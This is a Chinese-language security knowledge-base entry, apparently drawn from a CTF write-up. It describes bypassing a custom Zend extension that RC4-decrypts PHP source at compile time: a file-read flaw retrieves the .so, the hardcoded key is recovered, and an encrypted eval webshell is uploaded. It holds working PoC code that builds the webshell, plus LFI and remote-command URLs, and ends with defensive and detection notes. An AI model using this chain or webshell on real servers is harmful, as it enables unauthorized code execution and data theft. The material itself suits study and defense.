---
id: web-php-rce-zend-extension-rc4-compile-file-encrypted-webshell
title: 自定义 Zend 扩展在 compile_file 阶段 RC4 解密源码：LFI 读 .so 逆向密钥后上传加密 Webshell
type: scenario
domain: web
path: web/php/rce
technique: zend-extension-compile-file-rc4-webshell
aliases:
- PHP 扩展加密源码
- zend_compile_file 钩子
- my_compile_file RC4
- 加密 Webshell 上传
- zend_test 扩展逆向
- PHP 源码保护绕过
tags:
- web
- php
- zend-extension
- rc4
- webshell
- file-read
- reverse
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V771
  verified_at: '2026-11-14T17:30:57+08:00'
  notes: 已对照原文与图20-31核对：图20 PHP 7.4.30/phpinfo；图22 extension_dir 与 extension=zend_test；图23 IDA my_compile_file 中 RC4_set_key(v8,15LL,"abcsdfadfjiweur") 与 strstr("php")、file can't parse 分支；图24 解密 index.php; 图25 RC4 密文 473xeG4d+1FXOOiInKCC2LdFHDRL3s5i4ZuTj9iuNY0O83HcUA==；图26-29 webshell 执行、/etc/sudoers.bak 中 www-data NOPASSWD:/bin/chmod、sudo chmod 777 /flag 后读 flag。dedup 候选（Zend Guard 静态还原、加密马流量解密、前端 RC4 签名）非同链；dup-scan 无 pair。未复跑；无 sources/source_url。
---

## 一句话结论

当站点用自定义 Zend 扩展在 `zend_compile_file` 阶段把磁盘上的 PHP 源码先 RC4 解密再编译执行时，磁盘文件呈乱码、直接读源码无意义；攻击者可通过 `file_get_contents` 型 LFI 读取并逆向该扩展 `.so`，恢复算法与硬编码密钥（原文 `abcsdfadfjiweur`），再用同样算法加密一句话 Webshell 上传，扩展在编译时自动解密，访问即 RCE。

## 原理

- **Zend 扩展替换编译钩子**：PHP 扩展可以保存并替换全局函数指针 `zend_compile_file`（原文导出函数 `my_compile_file`）。请求任何 PHP 文件时，扩展先读原文件，判断内容里是否有 `php` 等标记，若匹配则以硬编码 key 做 RC4 解密，再把明文交给原始编译器；不匹配则报 `file can't parse`。
- **磁盘源码是密文**：因此 `index.php` 在磁盘上是 RC4 密文（原文 LFI 读出来是一团乱码），Web 服务器与扩展之间形成“自定义加密层”。这不是安全边界，因为解密逻辑与密钥都在服务器上的 `.so` 里。
- **LFI 读扩展**：应用自带 `?a=read&file=` 的 `file_get_contents` 读取（任意文件读原语），先读 `/usr/local/lib/php.ini` 得到 `extension_dir` 与 `extension=zend_test`，再读 `zend_test.so`，把二进制带回本地。
- **逆向恢复算法**：IDA 中 `my_compile_file` 可见 `RC4_set_key(v8, 15LL, "abcsdfadfjiweur")`、`RC4(...)` 再 `zend_stream_open`/`orig_compile_file` 调用链；字符串长度 15 对应密钥。由此得到 RC4(key) 的对称加解密。
- **构造加密 Webshell**：RC4 对称，用同一 key 加密 `<?php @eval($_REQUEST["x"]);?>` 得到密文（CyberChef RC4、Latin1 输入输出，或 PHP `openssl_encrypt(..., 'rc4')`），通过应用自带上传动作落盘为 `.php`；访问时扩展按同样流程解密执行。
- 关键点：源码加密/自研编译钩子只是提高阅读成本，**密钥与算法随扩展一起下发**，拿到 `.so` 即可离线复刻。

## 触发条件

- PHP 安装了替换 `zend_compile_file` 的自定义扩展，且扩展对含特定标记的文件做固定密钥解密。
- 存在任意文件读取原语（`file_get_contents`/LFI），可读取 `php.ini` 与扩展 `.so`。
- 存在文件上传或写入原语，可把加密后的 PHP 文件放到可访问目录。
- 扩展密钥硬编码或可从二进制中恢复（本例为明文字符串）。

## 利用步骤

1. 访问 `?a=version`/phpinfo，获取 `extension_dir`、已加载扩展与 PHP 版本、`Loaded Configuration File`。
2. 用任意文件读读取 `php.ini`，确认 `extension=zend_test` 与扩展路径。
3. 读取 `zend_test.so`（`?a=read&file=/usr/local/lib/php/extensions/no-debug-non-zts-20190902/zend_test.so > zend_test.so`）。
4. IDA 分析 `my_compile_file`：定位 `RC4_set_key` 的密钥字符串与 `RC4` 调用，确认“读文件→判断 php→RC4 解密→原编译器”。
5. 本地用相同 key 加密一句话木马，输出 Base64/Latin1 密文。
6. 通过应用的上传接口（原文 `?a=upload` 的 multipart）上传密文文件，文件名 `.php`；必要时用 curl 或十六进制模式避免 Burp 对二进制内容的破坏。
7. 访问 `/upload/<name>.php?<param>=system('id');` 验证命令执行，再按授权范围读取目标数据。

## PoC

RC4 加密 Webshell（PHP）：

```php
<?php
$key = "abcsdfadfjiweur";
$plain = '<?php @eval($_REQUEST["miaotony"]);?>';
echo base64_encode(openssl_encrypt($plain, 'rc4', $key, OPENSSL_RAW_DATA));
// 原文得到 473xeG4d+1FXOOiInKCC2LdFHDRL3s5i4ZuTj9iuNY0O83HcUA==
```

等价 Python：

```python
from arc4 import ARC4  # 或自行实现 RC4
import base64
print(base64.b64encode(ARC4(b"abcsdfadfjiweur").encrypt(b'<?php @eval($_REQUEST["miaotony"]);?>')))
```

上传后访问：

```text
/upload/miaotony.php?miaotony=system('ls -al /');
```

原文实测：解密后的 `index.php` 源码确认 `highlight_file("/var/index.txt")` 与上传/读取逻辑；上传 RC4 密文后 Webshell 正常执行，最终配合 sudo 配置读取 `/flag`。

## 变体与关联

- 变体：编译钩子也可在扩展中改 `zend_compile_string`、使用 AES/XOR/多层编码、或按文件头魔数判断；逆向入口相同（找 key 与解密函数）。
- 变体：若扩展只加密部分文件，读取未加密文件（如 `index.txt`、静态资源）可能直接泄露源码线索。
- 关联：[[code-analysis-reverse-obfuscation-php-eval-gzinflate-echo-unwrap]]（PHP 源码壳的通用还原思路）、[[web-php-file-inclusion-php-filter-base64-source-read]]（php://filter 读源码，遇到本场景会读到密文）。
- 关联：[[web-generic-file-inclusion-editor-file-get-contents-uploads-prefix-traversal]]（file_get_contents 型读取原语）。
- 注意：Burp 旧版本对 multipart 二进制可能丢字节，导致扩展报 `file can't parse`；改用 curl/hex 传输。

## 检测与防御

- 防御：源码加密/自研编译扩展不能作为安全边界；敏感逻辑与密钥应在服务端受控环境，不随扩展下发。
- 防御：修复任意文件读取（参数化路径、白名单、open_basedir）；上传目录禁止执行 PHP，上传文件重命名并校验内容。
- 防御：禁用不必要的 Zend 扩展，校验扩展签名与来源；限制 Web 进程对扩展目录的读取权限。
- 检测：`file_get_contents` 读取 `.so`/`php.ini`/扩展目录的请求；上传目录出现高熵（密文）PHP 文件；扩展名 `.php` 的内容缺少 `<?php` 明文特征；PHP 进程加载非官方扩展。
